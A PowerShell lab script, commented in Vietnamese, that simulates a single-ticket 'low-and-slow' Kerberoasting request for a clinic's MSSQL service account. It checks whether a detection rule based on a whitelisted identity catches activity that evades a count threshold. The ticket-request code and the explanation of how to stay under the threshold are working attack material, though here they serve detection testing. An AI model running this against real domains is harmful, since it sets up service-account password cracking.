<#
.SYNOPSIS
    variant_lowslow_single_ticket_0x12.ps1  (BIẾN THỂ 2C, chỉ dùng ở lần thu đánh giá)
    Kerberoast low-and-slow: xin ĐÚNG 1 vé TGS AES256 (0x12) cho MSSQLSvc từ tài khoản đã chiếm
    (không phải SVC_HIS_Sync), KHÔNG lặp, KHÔNG burst. Mục đích: chứng minh V4 bắt theo DẤU VẾT
    bắt buộc (vé tới SPN HIS do danh tính ngoài whitelist xin) chứ không theo mẫu đã tune.
.DESCRIPTION
    VÌ SAO QUAN TRỌNG (trả lời câu "luật chỉ bắt đúng mẫu thì sao", ghi vào quyển 5.4/5.6):
    - Biến thể này KHÁC các mẫu đã dùng lúc tune: chỉ 1 vé, rải chậm. Nó NÉ được SC2-V3 (ngưỡng đếm
      4769 trong cửa sổ: 1 vé < ngưỡng gte). Nhưng SC2-V4 vẫn bắt vì V4 không dựa vào số lượng hay
      encryption-type mà dựa vào NGỮ CẢNH: vé tới SPN MSSQLSvc do TargetUserName KHÔNG thuộc whitelist
      xin (whitelist = SVC_HIS_Sync tại WS01). Cùng máy WS01 với HIS client nhưng khác danh tính -> vẫn
      bị bắt. Đây là bằng chứng V4 tổng quát hóa ngoài mẫu tune.
    - BẮT BUỘC: biến thể chỉ chạy ở lần thu dùng để ĐÁNH GIÁ, KHÔNG dùng lúc tune ngưỡng V3,
      để giữ tính độc lập tune/test.
.NOTES
    Lab cô lập. MITRE T1558.003. Chạy trong ngữ cảnh tài khoản đã chiếm (vd BS_BacSi001 @ WS01),
    KHÔNG phải SVC_HIS_Sync. Dùng .NET native, không cần tool ngoài.
#>

param(
    [string]$Spn = "MSSQLSvc/SRV02.clinic.local:1433"
)

$ErrorActionPreference = "SilentlyContinue"

$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
"$(Get-Date -Format 'o'),SC2-2C-LOWSLOW,START" | Add-Content -Path $GtFile

Write-Host "[*] [SC2-2C BIEN THE low-and-slow] Xin DUNG 1 ve TGS AES 0x12 cho $Spn." -ForegroundColor Cyan
Write-Host "    Muc tieu: ne SC2-V3 (nguong dem), V4 van bat theo ngu canh (danh tinh ngoai whitelist)." -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
try {
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
    Write-Host "    Da xin 1 ve TGS cho $Spn (du kien 0x12). Token Id: $($token.Id)" -ForegroundColor Gray
}
catch {
    Write-Warning "Khong xin duoc ve. Kiem tra SPN: setspn -Q $Spn"
}

"$(Get-Date -Format 'o'),SC2-2C-LOWSLOW,END" | Add-Content -Path $GtFile

Write-Host "[+] [SC2-2C] Xong. Kiem DC01 Security 4769 (1 ban ghi, enc 0x12, TargetUserName = tai khoan da chiem)." -ForegroundColor Green
